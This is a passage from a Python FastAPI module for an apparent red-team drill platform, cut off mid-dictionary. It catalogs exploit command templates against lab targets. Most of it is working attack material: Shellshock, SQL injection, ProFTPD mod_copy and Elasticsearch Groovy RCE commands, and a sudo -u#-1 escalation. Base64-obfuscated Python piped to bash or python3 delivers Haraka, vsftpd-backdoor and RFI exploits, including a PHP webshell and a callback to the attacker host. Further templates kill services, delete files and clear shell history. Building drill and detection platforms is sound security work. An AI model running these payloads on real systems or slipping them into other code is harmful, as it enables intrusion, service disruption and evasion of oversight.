"""Editable IF-01 action catalog and V1.0 reference entries."""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel, ConfigDict, Field

import repository as repo

router = APIRouter(prefix='/validation/action-mappings')

# ── 机器判据与可执行模板（动作执行引擎 M3，2026-11-30）──
# success_judge=引擎 grep 判据（success_criteria 保留为人读说明）；
# sqli 模板用 base64 包裹（引号免疫，__TIP__ 解码后按 target_ip 替换）。
CSLE_MACHINE = {
    'ExploitCsleShellshock': {
        'command_template': "curl -s -H 'User-Agent: () { :; }; echo Content-Type: text/plain; echo; /bin/echo DRILL_RCE_OK' http://{target_ip}/cgi-bin/vulnerable",
        'success_judge': 'DRILL_RCE_OK',
    },
    'ExploitCsleHeartbleed': {
        'command_template': 'nmap --script ssl-heartbleed -p 443 {target_ip}',
        'success_judge': 'VULNERABLE',
    },
    'ExploitCsleSqli': {
        'command_template': 'echo Y3VybCAtcyAtWCBQT1NUIC1kICJ1c2VybmFtZT0nIE9SICcxJz0nMScgLS0gJnBhc3N3b3JkPXgiIGh0dHA6Ly9fX1RJUF9fL2xvZ2luLnBocCA+L2Rldi9udWxsCmN1cmwgLXMgLVggUE9TVCAtZCAidXNlcm5hbWU9JyBVTklPTiBTRUxFQ1Qgc2VjcmV0LGRhdGEgRlJPTSBzZWNyZXRzIC0tICZwYXNzd29yZD14IiBodHRwOi8vX19USVBfXy9sb2dpbi5waHA= | base64 -d | sed "s/__TIP__/{target_ip}/g" | bash',
        'success_judge': 'FLAG{',
    },
    'ExploitCsleProftpd3306': {
        'command_template': 'bash -c "printf \'USER victim\\r\\nPASS ftp3306\\r\\nSITE CPFR /opt/payload.php\\r\\nSITE CPTO /var/www/html/x.php\\r\\nQUIT\\r\\n\' | timeout 5 nc {target_ip} 21 >/dev/null; curl -s http://{target_ip}/x.php?c=id"',
        'success_judge': 'uid=',
    },
    'ExploitCslePhpmailer10033': {
        'command_template': 'bash /opt/exploit.sh {target_ip} && curl -s http://{target_ip}/backdoor.php?c=id',
        'success_judge': 'uid=',
    },
    'ExploitCsleSudo0426': {
        'command_template': 'bash -c "sshpass -p ftp3306 ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null victim@{target_ip} \'sudo -u#-1 id\' 2>/dev/null"',
        'success_judge': 'uid=0',
    },
    'ExploitCsleEs1427': {
        'command_template': 'bash -c \'curl -s -X POST http://{target_ip}:9200/_search -H "Content-Type: application/json" --data-binary @- <<JSON\n{"size":1,"script_fields":{"exp":{"script":"java.lang.Math.class.forName(\\"java.lang.Runtime\\").getRuntime().exec(\\"id\\").getText()"}}}\nJSON\'',
        'success_judge': 'uid=',
    },
    # CVE-2016-1000282 Haraka SMTP（2026-12-02 C6 新增；非 CSLE 复刻，不带 csle 前缀——键=条目名，路由按 exploit_id）
    # base64 包裹 python3 投递脚本（引号免疫）：本机起 18080 监听 + smtplib 投递 MSF 同款双层 zip，
    # payload=靶机 curl 回连 /DRILL_RCE_OK；监听把收到的请求行原样打印到 stdout（judge 子串判定）。
    # 盲打：服务端 450 'Error unpacking archive' 仅为触发信号，判据只认回连标记（C6-0 实测通过）。
    'ExploitHarakaRce': {
        'command_template': 'echo IiIiRXhwbG9pdEhhcmFrYVJjZSDmlLvlh7vkvqfmipXpgJLohJrmnKzvvIjlvIDlj5HniYjvvIzot5HlnKjmlLvlh7voioLngrkgcHl0aG9uM++8iQrnnJ/lrp7mqKHmnb8gPSDmnKzmlofku7YgYmFzZTY0IOWQjueUsSBzZWQg5pu/5o2iIF9fVElQX18g4oaSIOebruaghyBJUO+8jOe7jyBiYXNlNjQgLWQgfCBweXRob24zIOaJp+ihjOOAggrmtYHnqIs6IOi1t+acrOWcsCBIVFRQIOebkeWQrCgxODA4MCkg4oaSIOWPkeeOsOacrOacuumdouWQkeebruagh+eahCBJUCDihpIgTVNGIOWQjOasvuWPjCB6aXAg5oqV6YCSIOKGkgogICAgICBwYXlsb2FkPeebruagh+acuiBjdXJsIOWbnui/niDihpIg55uR5ZCs5pS25Yiw6K+35rGC6KGM5Y6f5qC35omT5Y2w77yIanVkZ2Ug6Z2gIHN0ZG91dCDlh7rnjrAgRFJJTExfUkNFX09L77yJCuS4jeiHquaJk+WNsOagh+iusO+8jOadnOe7neWBh+aIkOWKn++8mzE1cyDnqpflj6PmlLbkuI3liLDlm57ov57ljbPpnZnpu5jpgIDlh7rvvIjlpoLlrp4gRkFJTO+8ieOAggoiIiIKaW1wb3J0IHNtdHBsaWIsIHNvY2tldCwgdGhyZWFkaW5nLCB0aW1lLCB6aXBmaWxlCmZyb20gZW1haWwubWltZS5hcHBsaWNhdGlvbiBpbXBvcnQgTUlNRUFwcGxpY2F0aW9uCmZyb20gZW1haWwubWltZS5tdWx0aXBhcnQgaW1wb3J0IE1JTUVNdWx0aXBhcnQKZnJvbSBlbWFpbC5taW1lLnRleHQgaW1wb3J0IE1JTUVUZXh0CmZyb20gaW8gaW1wb3J0IEJ5dGVzSU8KClRBUkdFVCA9ICdfX1RJUF9fJyAgICAgICAgICAjIHNlZCDljaDkvY0KQ0FMTEJBQ0tfUE9SVCA9IDE4MDgwCldBSVRfU0VDT05EUyA9IDE1CgoKZGVmIGJ1aWxkX3ppcChjbWQpOgogICAgZGVmIG1rKGVudHJpZXMpOgogICAgICAgIGIgPSBCeXRlc0lPKCkKICAgICAgICB6ZiA9IHppcGZpbGUuWmlwRmlsZShiLCAnYScsIHppcGZpbGUuWklQX0RFRkxBVEVELCBGYWxzZSkKICAgICAgICBmb3IgbmFtZSwgZGF0YSBpbiBlbnRyaWVzOgogICAgICAgICAgICB6Zi53cml0ZXN0cihuYW1lLCBkYXRhKQogICAgICAgIGZvciB6IGluIHpmLmZpbGVsaXN0OgogICAgICAgICAgICB6LmNyZWF0ZV9zeXN0ZW0gPSAwCiAgICAgICAgemYuY2xvc2UoKQogICAgICAgIHJldHVybiBiLmdldHZhbHVlKCkKICAgIGlubmVyID0gbWsoWygnaGFyYWtpcmkudHh0JywgJ2xvcmVtIGlwc3VtIGRvbG9yIHNpdCBhbWV0JyldKQogICAgcmV0dXJuIG1rKFsoJ2EiOyVzO2VjaG8gImEuemlwJyAlIGNtZCwgaW5uZXIpXSkKCgpjbGFzcyBMaXN0ZW5lcih0aHJlYWRpbmcuVGhyZWFkKToKICAgIGRhZW1vbiA9IFRydWUKCiAgICBkZWYgcnVuKHNlbGYpOgogICAgICAgIHNydiA9IHNvY2tldC5zb2NrZXQoKQogICAgICAgIHNydi5zZXRzb2Nrb3B0KHNvY2tldC5TT0xfU09DS0VULCBzb2NrZXQuU09fUkVVU0VBRERSLCAxKQogICAgICAgIHNydi5iaW5kKCgnMC4wLjAuMCcsIENBTExCQUNLX1BPUlQpKQogICAgICAgIHNydi5saXN0ZW4oNCkKICAgICAgICBzcnYuc2V0dGltZW91dChXQUlUX1NFQ09ORFMgKyAzMCkgICMg6KaG55uW5pyN5Yqh56uvIGJzZHRhciAzMHMg5aSE55CG56qX5Y+j77yINDUwIOaZmuWIsOaXtuebkeWQrOS7jea0u+edgO+8iQogICAgICAgIHdoaWxlIFRydWU6CiAgICAgICAgICAgIHRyeToKICAgICAgICAgICAgICAgIGNvbm4sIF8gPSBzcnYuYWNjZXB0KCkKICAgICAgICAgICAgZXhjZXB0IHNvY2tldC50aW1lb3V0OgogICAgICAgICAgICAgICAgcmV0dXJuCiAgICAgICAgICAgIGV4Y2VwdCBPU0Vycm9yOgogICAgICAgICAgICAgICAgcmV0dXJuCiAgICAgICAgICAgIGNvbm4uc2V0dGltZW91dCgzKQogICAgICAgICAgICB0cnk6CiAgICAgICAgICAgICAgICByZXEgPSBjb25uLnJlY3YoMjA0OCkuZGVjb2RlKCd1dGYtOCcsICdyZXBsYWNlJykuc3BsaXQoJ1xyXG4nKVswXQogICAgICAgICAgICAgICAgaWYgcmVxOgogICAgICAgICAgICAgICAgICAgIHByaW50KHJlcSkKICAgICAgICAgICAgICAgICAgICByZXR1cm4gICMg5pS25Yiw5Zue6L+e5qCH6K6w5Y2z5pS25belCiAgICAgICAgICAgIGV4Y2VwdCBFeGNlcHRpb246CiAgICAgICAgICAgICAgICBwYXNzCiAgICAgICAgICAgIGZpbmFsbHk6CiAgICAgICAgICAgICAgICB0cnk6CiAgICAgICAgICAgICAgICAgICAgY29ubi5jbG9zZSgpCiAgICAgICAgICAgICAgICBleGNlcHQgRXhjZXB0aW9uOgogICAgICAgICAgICAgICAgICAgIHBhc3MKCgpkZWYgbG9jYWxfaXBfdG93YXJkKGRzdCk6CiAgICBzID0gc29ja2V0LnNvY2tldCgpCiAgICB0cnk6CiAgICAgICAgcy5jb25uZWN0KChkc3QsIDI1KSkKICAgICAgICByZXR1cm4gcy5nZXRzb2NrbmFtZSgpWzBdCiAgICBmaW5hbGx5OgogICAgICAgIHMuY2xvc2UoKQoKCmRlZiBtYWluKCk6CiAgICBsaXAgPSBsb2NhbF9pcF90b3dhcmQoVEFSR0VUKQogICAgcGF5bG9hZCA9ICdjdXJsIC1zIC0tbWF4LXRpbWUgMTAgaHR0cDovLyVzOiVkL0RSSUxMX1JDRV9PSycgJSAobGlwLCBDQUxMQkFDS19QT1JUKQogICAgTGlzdGVuZXIoKS5zdGFydCgpCgogICAgbXNnID0gTUlNRU11bHRpcGFydCgpCiAgICBtc2dbJ1N1YmplY3QnXSA9ICdoYXJha2lyaScKICAgIG1zZ1snRnJvbSddID0gJ2Zvb0BleGFtcGxlLmNvbScKICAgIG1zZ1snVG8nXSA9ICdhZG1pbkBsb2NhbGhvc3QnCiAgICBtc2cuYXR0YWNoKE1JTUVUZXh0KCdoYXJha2lyaScpKQogICAgcGFydCA9IE1JTUVBcHBsaWNhdGlvbihidWlsZF96aXAocGF5bG9hZCksIE5hbWU9J2hhcmFraXJpLnppcCcpCiAgICBwYXJ0WydDb250ZW50LURpc3Bvc2l0aW9uJ10gPSAnYXR0YWNobWVudDsgZmlsZW5hbWU9ImhhcmFraXJpLnppcCInCiAgICBtc2cuYXR0YWNoKHBhcnQpCgogICAgcyA9IHNtdHBsaWIuU01UUChUQVJHRVQsIDI1LCB0aW1lb3V0PTIwKQogICAgdHJ5OgogICAgICAgIHMuc2VuZG1haWwoJ2Zvb0BleGFtcGxlLmNvbScsIFsnYWRtaW5AbG9jYWxob3N0J10sIG1zZy5hc19zdHJpbmcoKSkKICAgICAgICBwcmludCgnWypdIG1haWwgYWNjZXB0ZWQgKDI1MCknKQogICAgZXhjZXB0IHNtdHBsaWIuU01UUERhdGFFcnJvciBhcyBlcnI6CiAgICAgICAgcHJpbnQoJ1sqXSBzbXRwICVzOiAlcycgJSAoZXJyLnNtdHBfY29kZSwgKGVyci5zbXRwX2Vycm9yIG9yIGInJylbOjEyMF0pKQogICAgZmluYWxseToKICAgICAgICB0cnk6CiAgICAgICAgICAgIHMucXVpdCgpCiAgICAgICAgZXhjZXB0IEV4Y2VwdGlvbjoKICAgICAgICAgICAgcGFzcwogICAgdGltZS5zbGVlcChXQUlUX1NFQ09ORFMpCgoKaWYgX19uYW1lX18gPT0gJ19fbWFpbl9fJzoKICAgIG1haW4oKQo= | base64 -d | sed "s/__TIP__/{target_ip}/g" | python3 -',
        'success_judge': 'DRILL_RCE_OK',
    },
    # CVE-2011-2523（2026-12-03 C7 新增）：vsftpd 2.3.4 后门（2011 发布 tarball 供应链污染）。
    # 靶标镜像 target-vsftpd:v1 由 C7-1 构建（ubuntu 22.04 + 干净 2.3.4 源码 snapshot sha256 b466edf9 + 原版 infection.diff）。
    'ExploitVsftpdBackdoor': {
        'command_template': 'echo IiIiQ1ZFLTIwMTEtMjUyMyB2c2Z0cGQgMi4zLjQg5ZCO6Zeo5Yip55So77yI5o6I5p2DIENPUkUg5rKZ566x5ryU57uD77yJCuW6j+WIl++8mlVTRVIg5ZCrICc6KScgKyBQQVNT77yI54m55p2D55m75b2V6Lev5b6EIHN0cl9jb250YWluc19zcGFjZSDmo4DmtYvlkb3kuK3vvIkKICAgICAg4oaSIOmdtuacuiB2c2Zfc3lzdXRpbF9leHRyYSDnu5EgNjIwMCByb290IHNoZWxsIOKGkiDmlLvlh7vkvqfov54gNjIwMCDlj5EgaWQK5Yik5o2u77ya6L6T5Ye65ZCrIHVpZD0wKHJvb3QpCiIiIgppbXBvcnQgc29ja2V0CmltcG9ydCB0aW1lCgpUSVAgPSAnX19USVBfXycgICAgICAgICAgIyBzZWQg5pu/5o2i5Li655uu5qCHIElQCkJBQ0tET09SX1BPUlQgPSA2MjAwCgpzID0gc29ja2V0LmNyZWF0ZV9jb25uZWN0aW9uKChUSVAsIDIxKSwgOCkKcy5zZXR0aW1lb3V0KDUpCnByaW50KCdbKl0gYmFubmVyOicsIHMucmVjdigxMjApLmRlY29kZShlcnJvcnM9J3JlcGxhY2UnKS5zdHJpcCgpKQpzLnNlbmQoYidVU0VSIHg6KVxyXG4nKQp0aW1lLnNsZWVwKDAuMykKcy5zZW5kKGInUEFTUyBkcmlsbFxyXG4nKQp0cnk6CiAgICBzLnJlY3YoMTIwKQpleGNlcHQgRXhjZXB0aW9uOgogICAgcGFzcwpzLmNsb3NlKCkKCnRpbWUuc2xlZXAoMS41KQpvdXQgPSBiJycKdHJ5OgogICAgYiA9IHNvY2tldC5jcmVhdGVfY29ubmVjdGlvbigoVElQLCBCQUNLRE9PUl9QT1JUKSwgOCkKICAgIGIuc2V0dGltZW91dCg1KQogICAgYi5zZW5kKGInaWQ7IHVuYW1lIC1tOyBleGl0XG4nKQogICAgdGltZS5zbGVlcCgxKQogICAgd2hpbGUgVHJ1ZToKICAgICAgICBjaHVuayA9IGIucmVjdigxMDI0KQogICAgICAgIGlmIG5vdCBjaHVuazoKICAgICAgICAgICAgYnJlYWsKICAgICAgICBvdXQgKz0gY2h1bmsKZXhjZXB0IEV4Y2VwdGlvbiBhcyBlcnI6CiAgICBwcmludCgnWyFdIDYyMDAgZmFpbDonLCBlcnIpCnByaW50KCdbNjIwMF0nLCBvdXQuZGVjb2RlKGVycm9ycz0ncmVwbGFjZScpLnN0cmlwKCkpCg== | base64 -d | sed "s/__TIP__/{target_ip}/g" | python3 -',
        'success_judge': 'uid=0',
    },
    # 文件包含 RFI（2026-12-03 C8 新增）：DVWA fi 缺陷形态复刻，无 CVE（配置类缺陷）→ 清单显式预写 exploit_id。
    # 靶标镜像 target-dvwa-fi:v1 由 C8-1 构建（ubuntu 22.04 + apache2 + php8.1 + allow_url_include=On）。
    'ExploitDvwaRfi': {
        'command_template': 'echo IiIi5paH5Lu25YyF5ZCrIFJGSSDliKnnlKjvvIhEVldBIGZpIOe8uumZt+W9ouaAgemdtuagh++8jOaOiOadgyBDT1JFIOaymeeusea8lOe7g++8iQrluo/liJfvvJrmlLvlh7vkvqfkuLTml7YgSFRUUCDmnI3liqHmiZjnrqEgc2hlbGwudHh077yIPD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz7vvIkKICAgICAg4oaSIOivt+axgumdtuaghyAvZmkvaW5kZXgucGhwP3BhZ2U9aHR0cDovLzzmlLvlh7vkvqc+Ojxwb3J0Pi9zaGVsbC50eHQmY21kPWlkCiAgICAgIOKGkiBpbmNsdWRlIOi/nOeoi+a6kOeggeaJp+ihjO+8jHN5c3RlbSDovpPlh7rlkIzmraXlm57mmL7vvIhhcGFjaGUg5LulIHd3dy1kYXRhIOi/kOihjO+8iQrliKTmja7vvJrlk43lupTlkKsgdWlkPQoiIiIKaW1wb3J0IGh0dHAuc2VydmVyCmltcG9ydCBzb2NrZXQKaW1wb3J0IHNvY2tldHNlcnZlcgppbXBvcnQgdGhyZWFkaW5nCmltcG9ydCB0aW1lCmltcG9ydCB1cmxsaWIucmVxdWVzdAoKVElQID0gJ19fVElQX18nICAgICAgICAgICMgc2VkIOabv+aNouS4uuebruaghyBJUApQT1JUID0gODgwOAoKCmRlZiBsb2NhbF9pcF90b3dhcmQoZHN0KToKICAgIHMgPSBzb2NrZXQuc29ja2V0KCkKICAgIHRyeToKICAgICAgICBzLmNvbm5lY3QoKGRzdCwgODApKQogICAgICAgIHJldHVybiBzLmdldHNvY2tuYW1lKClbMF0KICAgIGZpbmFsbHk6CiAgICAgICAgcy5jbG9zZSgpCgoKbGlwID0gbG9jYWxfaXBfdG93YXJkKFRJUCkKCgpjbGFzcyBIYW5kbGVyKGh0dHAuc2VydmVyLkJhc2VIVFRQUmVxdWVzdEhhbmRsZXIpOgogICAgZGVmIGRvX0dFVChzZWxmKToKICAgICAgICBib2R5ID0gYic8P3BocCBzeXN0ZW0oJF9HRVRbImNtZCJdKTsgPz4nCiAgICAgICAgc2VsZi5zZW5kX3Jlc3BvbnNlKDIwMCkKICAgICAgICBzZWxmLnNlbmRfaGVhZGVyKCdDb250ZW50LVR5cGUnLCAndGV4dC9wbGFpbicpCiAgICAgICAgc2VsZi5zZW5kX2hlYWRlcignQ29udGVudC1MZW5ndGgnLCBzdHIobGVuKGJvZHkpKSkKICAgICAgICBzZWxmLmVuZF9oZWFkZXJzKCkKICAgICAgICBzZWxmLndmaWxlLndyaXRlKGJvZHkpCgogICAgZGVmIGxvZ19tZXNzYWdlKHNlbGYsICphcmdzKToKICAgICAgICBwYXNzCgoKc3J2ID0gc29ja2V0c2VydmVyLlRDUFNlcnZlcigoJzAuMC4wLjAnLCBQT1JUKSwgSGFuZGxlcikKdGhyZWFkaW5nLlRocmVhZCh0YXJnZXQ9c3J2LnNlcnZlX2ZvcmV2ZXIsIGRhZW1vbj1UcnVlKS5zdGFydCgpCnByaW50KCdbKl0gaG9zdGluZyBzaGVsbC50eHQgYXQgaHR0cDovLyVzOiVkL3NoZWxsLnR4dCcgJSAobGlwLCBQT1JUKSkKCnVybCA9ICdodHRwOi8vJXMvZmkvaW5kZXgucGhwP3BhZ2U9aHR0cDovLyVzOiVkL3NoZWxsLnR4dCZjbWQ9aWQnICUgKFRJUCwgbGlwLCBQT1JUKQp0cnk6CiAgICByZXNwID0gdXJsbGliLnJlcXVlc3QudXJsb3Blbih1cmwsIHRpbWVvdXQ9MTIpCiAgICBwcmludCgnW3Jlc3BdJywgcmVzcC5yZWFkKCkuZGVjb2RlKGVycm9ycz0ncmVwbGFjZScpLnN0cmlwKCkpCmV4Y2VwdCBFeGNlcHRpb24gYXMgZXJyOgogICAgcHJpbnQoJ1shXSBmYWlsOicsIGVycikKc3J2LnNodXRkb3duKCkK | base64 -d | sed "s/__TIP__/{target_ip}/g" | python3 -',
        'success_judge': 'uid=',
    },
}


# ── CybORG 红方九动作固定字段（动作执行引擎，2026-11-30 设计文档 §五）──
# 词表固定：接口只认这九个名字；ExploitCsle* 为 ExploitRemoteService 的内部选择器。
# 命令为 Kali 一期实现基线（手册实测命令）；success_judge 三形态（子串/re:|任一）。
CYBORG_ENTRIES = {
    'DiscoverRemoteSystems': {
        'command_template': 'nmap -sn -n {cidr}',
        'success_judge': 're:[1-9][0-9]* hosts? up',
        'expected_output': '存活主机清单（≥1 即成功）',
        'attck': 'TA0043',
        'alert_sids': [],
    },
    'ServiceDiscovery': {
        # params.mode=aggressive/stealth 两档；激进 1 步易告警，隐蔽 3 步低速率
        'command_template': 'bash -c \'if [ "{mode}" = stealth ]; then nmap -sS -sV -T2 -n --top-ports 100 {target_ip}; else nmap -sV --version-intensity 5 -T4 -n {target_ip}; fi\'',
        'success_judge': 're:[0-9]{1,5}/tcp +open',
        'expected_output': '开放端口与服务版本清单',
        'attck': 'TA0043',
        'alert_sids': ['ET 1:2016159 NMAP Scripting UA（激进档预期）'],
    },
    'DiscoverDeception': {
        'command_template': 'nmap -sV {target_ip}',
        'success_judge': '可疑诱饵端口清单（非空）',
        'judge_hook': 'deception_scan',
        'expected_output': 'banner 与服务指纹错配的端口清单',
        'attck': 'TA0007',
        'alert_sids': [],
    },
    'ExploitRemoteService': {
        # 命令由 params.exploit_id 路由到内部选择器（ExploitCsle* 实现库）动态解析
        'command_template': '',  # 引擎按 exploit_id 填充
        'success_judge': '',  # 随选择器
        'expected_output': '会话/凭据/利用输出标记（随 exploit_id）',
        'attck': 'TA0008/TA0001',
        'alert_sids': [],
    },
    'PrivilegeEscalate': {
        'command_template': '',  # judge_hook=privesc 三层调度
        'success_judge': 'uid=0|(root)',
        'judge_hook': 'privesc',
        'enum_template': 'sudo -l 2>&1; find / -perm -4000 -type f 2>/dev/null | head -20',
        'expected_output': '提权尝试记录（uid 变化或失败原因）',
        'attck': 'TA0004',
        'alert_sids': [],
    },
    'DegradeServices': {
        'command_template': 'bash -c \'for i in 1 2 3; do pkill -f "{service}" 2>/dev/null; sleep 2; done; true\'',
        'success_judge': '探活由通变不通',
        'judge_hook': 'degrade_probe',
        'expected_output': '前后探活对比（before/after HTTP 码）',
        'attck': 'TA0040',
        'alert_sids': [],
    },
    'Impact': {
        # 经既有 RCE 通道；本平台无 OT 靶标，映射现有业务服务（apache/redis 等）。
        # impact_probe 钩子：中继 kill+清状态 → 原始通道探活确认不通（§五-8）
        'command_template': 'bash -c \'pkill -f "{service}" 2>/dev/null; rm -f /var/run/{service}.pid 2>/dev/null; rm -f /tmp/{service}.state 2>/dev/null; true\'',
        'judge_hook': 'impact_probe',
        'success_judge': '',
        'expected_output': '服务进程终止确认',
        'attck': 'TA0040',
        'alert_sids': [],
    },
    'Withdraw': {
        'command_template': 'bash -c \'for f in {artifacts}; do rm -f "$f" 2>/dev/null; done; history -c; true\'',
        'success_judge': '',
        'expected_output': '工件清理与会话清零',
        'attck': 'TA0005',
        'alert_sids': [],
    },
    'Sleep': {
        'command_template': 'sleep {duration}',
        'success_judge': '',  # 空判据=恒真
        'expected_output': '无（不产生告警即为预期）',
        'attck': '',
        'alert_sids': [],
    },
}
CYBORG_NAMES = tuple(CYBORG_ENTRIES)
COLLECTION = 'validation_action_mappings'
CATALOG = 'catalog'
DEFAULT_VERSION = 'validation/1'
REFERENCE_ACTIONS = {
    'DiscoverRemoteSystems': ('发现远程系统', '1'),
    'ServiceDiscovery': ('服务发现', '激进 1 / 隐蔽 3'),
    'DiscoverDeception': ('发现诱饵', '2'),
    'ExploitRemoteService': ('远程服务利用', '4'),
    'PrivilegeEscalate': ('权限提升', '2'),
    'DegradeServices': ('服务降质', '2'),
    'Impact': ('影响', '2'),
    'Withdraw': ('撤离', '1'),
    'Sleep': ('等待', '1'),
}

# CSLE 复刻靶标的 exploit 条目（C5 收口 2026-11-25）：命令模板 + 成功判据 + 预期告警 sid，
# 素材取 C2–C4 已实测触发命令。带 simulation_steps（文档对照语义，受理时明确拒绝执行）
# ——通用命令模板执行器为独立后续项，落地后再摘掉该标记接入执行。
# 预期告警对照见 offline/rules/CSLE签名对照.md（DRILL 自定义规则 sid 10001xx 段）。
CSLE_EXPLOIT_ENTRIES = {
    'ExploitCsleShellshock': {
        'action_name': 'ExploitCsleShellshock',
        'label': 'CSLE Shellshock 利用',
        'description': 'CVE-2014-6271 靶标（target-csle-shellshock, 80/cgi-bin/vulnerable）',
        'exploit_id': 'csle-shellshock',
        'cve': ['CVE-2014-6271'],
        'command_template': "curl -s -H 'User-Agent: () { :; }; /bin/touch /tmp/pwn' http://{target_ip}/cgi-bin/vulnerable",
        'success_criteria': '靶机容器内 /tmp/pwn 生成（www-data 命令执行；注入命令用绝对路径，cgid PATH 无 /usr/bin）',
        'expected_alerts': [
            'Talos 1:31978 OS-OTHER Bash CGI environment variable injection attempt (http_header)'
        ],
        'simulation_steps': '1',
    },
    'ExploitCsleHeartbleed': {
        'action_name': 'ExploitCsleHeartbleed',
        'label': 'CSLE Heartbleed 探测',
        'description': 'CVE-2014-0160 靶标（target-csle-heartbleed, openssl 1.0.1e s_server 443）',
        'exploit_id': 'csle-heartbleed',
        'cve': ['CVE-2014-0160'],
        'command_template': 'nmap --script ssl-heartbleed -p 443 {target_ip}',
        'success_criteria': 'nmap 输出 VULNERABLE（心跳响应泄漏内存）',
        'expected_alerts': [
            'Talos 1:30514-30517/30777 系 SERVER-OTHER OpenSSL large heartbeat response（响应侧 to_client，443）'
        ],
        'simulation_steps': '1',
    },
    'ExploitCsleSqli': {
        'action_name': 'ExploitCsleSqli',
        'label': 'CSLE SQL 注入利用',
        'description': 'SQL 注入靶标（target-csle-sqli, 80/login, 自写精简应用, 注入类无 CVE 编号）',
        'exploit_id': 'csle-sqli',
        'cve': [],
        'command_template': "curl -s -X POST -d \"username=' OR '1'='1' -- &password=x\" http://{target_ip}/login.php  # 拖库: username=' UNION SELECT secret,data FROM secrets -- ",
        'success_criteria': '响应出现登录绕过（Welcome + 用户列表）；UNION 拖库返回 FLAG{sql_injection_docked}',
        'expected_alerts': ['DRILL 1:1000101（sqli OR 1=1 注入特征）'],
        'simulation_steps': '1',
    },
    'ExploitCsleProftpd3306': {
        'action_name': 'ExploitCsleProftpd3306',
        'label': 'CSLE ProFTPD mod_copy 利用',
        'description': 'CVE-2015-3306 靶标（target-csle-proftpd-3306, 21 ftp + 80 http）',
        'exploit_id': 'csle-proftpd-3306',
        'cve': ['CVE-2015-3306'],
        'command_template': "ftp 凭据 victim/ftp3306 登录 → SITE CPFR /opt/payload.php → SITE CPTO /var/www/html/x.php → curl 'http://{target_ip}/x.php?c=id'",
        'success_criteria': 'GET /x.php?c=id 返回 uid=33(www-data)——mod_copy 搬运 payload 成 RCE',
        'expected_alerts': ['DRILL 1:1000102（SITE CPFR mod_copy 特征, ftp 21）'],
        'simulation_steps': '1',
    },
    'ExploitCslePhpmailer10033': {
        'action_name': 'ExploitCslePhpmailer10033',
        'label': 'CSLE PHPMailer 利用',
        'description': 'CVE-2016-10033 靶标（target-csle-phpmailer-10033, 80, webroot=/www）',
        'exploit_id': 'csle-phpmailer-10033',
        'cve': ['CVE-2016-10033'],
        'command_template': 'bash /opt/exploit.sh {target_ip}  # 镜像内置原版 opsxcq exploit.sh（multipart POST sender 注入 -X 写 /www/backdoor.php）',
        'success_criteria': 'GET http://{target_ip}/backdoor.php?cmd=id 返回 uid=33（Subject 原文执行）',
        'expected_alerts': ['DRILL 1:1000103（sender 注入 -X 写 backdoor.php 特征）'],
        'simulation_steps': '1',
    },
    'ExploitCsleSudo0426': {
        'action_name': 'ExploitCsleSudo0426',
        'label': 'CSLE sudo 提权',
        'description': '老版本 sudo 提权靶标（target-csle-sudo-0426, 22 sshd, 凭据 victim/ftp3306）',
        'exploit_id': 'csle-sudo-0426',
        'cve': ['CVE-2010-0426', 'CVE-2019-14287'],
        'command_template': 'ssh victim@{target_ip}  # 凭据 ftp3306, ssh 会话天然带 tty → sudo -u#-1 find -exec id \\;',
        'success_criteria': '输出 uid=0(root)——CVE-2019-14287 语义（sudo -u#-1 绕过用户限制；1.7.2/1.8.13 均受影响）',
        'expected_alerts': [],
        'alert_note': '本地提权不产生网络特征（SSH 加密隧道内），IDS 侧无预期告警——演练判定只看命令输出',
        'simulation_steps': '1',
    },
    'ExploitCsleEs1427': {
        'action_name': 'ExploitCsleEs1427',
        'label': 'CSLE Elasticsearch Groovy 利用',
        'description': 'CVE-2015-1427 靶标（target-csle-es1427, 9200, ES 1.4.2 + openjdk8）',
        'exploit_id': 'csle-es1427',
        'cve': ['CVE-2015-1427'],
        # base64 包裹 python3 投递脚本（引号免疫, __TIP__ 解码后按 target_ip 替换）——与 sqli/haraka 先例同款。
        # 旧模板是描述性伪命令（POST ... body: 引号嵌套会被 shell 吃掉, 实际不可执行），2026-12-09 补齐。
        'command_template': 'echo IiIiQ1ZFLTIwMTUtMTQyNyBFbGFzdGljc2VhcmNoIEdyb292eSDmspnnrrHpgIPpgLjliKnnlKjvvIjku4XmjojmnYPmvJTnu4Pnjq/looPvvInjgIIKUE9TVCAvX3NlYXJjaCDluKYgc2NyaXB0X2ZpZWxkcyBHcm9vdnk6IFJ1bnRpbWUuZXhlYygiaWQiKS5nZXRUZXh0KCkKRVMgMS40LjIg5ZON5bqUIGZpZWxkcy5leHAudmFsdWVbMF0g5Zue5pi+IHVpZD3vvIhqYXZhIOeUqOaIt++8ieKAlOKAlOmcgCBzdGFydHVwIOW3suWGmeWFpeagt+S+i+aWh+aho+OAgiIiIgppbXBvcnQganNvbgppbXBvcnQgdXJsbGliLnJlcXVlc3QKClRJUCA9ICdfX1RJUF9fJwpHUk9PVlkgPSAnamF2YS5sYW5nLk1hdGguY2xhc3MuZm9yTmFtZSgiamF2YS5sYW5nLlJ1bnRpbWUiKS5nZXRSdW50aW1lKCkuZXhlYygiaWQiKS5nZXRUZXh0KCknCmJvZHkgPSB7J3NjcmlwdF9maWVsZHMnOiB7J2V4cCc6IHsnc2NyaXB0JzogR1JPT1ZZfX19CnJlcSA9IHVybGxpYi5yZXF1ZXN0LlJlcXVlc3QoCiAgICAnaHR0cDovLyVzOjkyMDAvX3NlYXJjaCcgJSBUSVAsCiAgICBkYXRhPWpzb24uZHVtcHMoYm9keSkuZW5jb2RlKCksCiAgICBoZWFkZXJzPXsnQ29udGVudC1UeXBlJzogJ2FwcGxpY2F0aW9uL2pzb24nfSwKKQpyZXNwID0ganNvbi5sb2FkKHVybGxpYi5yZXF1ZXN0LnVybG9wZW4ocmVxLCB0aW1lb3V0PTEyKSkKaGl0cyA9IHJlc3AuZ2V0KCdoaXRzJywge30pLmdldCgnaGl0cycsIFtdKQppZiBoaXRzOgogICAgcHJpbnQoaGl0c1swXS5nZXQoJ2ZpZWxkcycsIHt9KS5nZXQoJ2V4cCcsIFsnJ10pWzBdKQplbHNlOgogICAgcHJpbnQoJ1shXSBubyBoaXRzIC0g6Z225qCH57y65qC35L6L5paH5qGjKOajgOafpSBzdGFydHVwIOeahCBibG9nL3VzZXIg57Si5byV5YaZ5YWlKScpCg== | base64 -d | sed "s/__TIP__/{target_ip}/g" | python3 -',
        'success_judge': 'uid=',
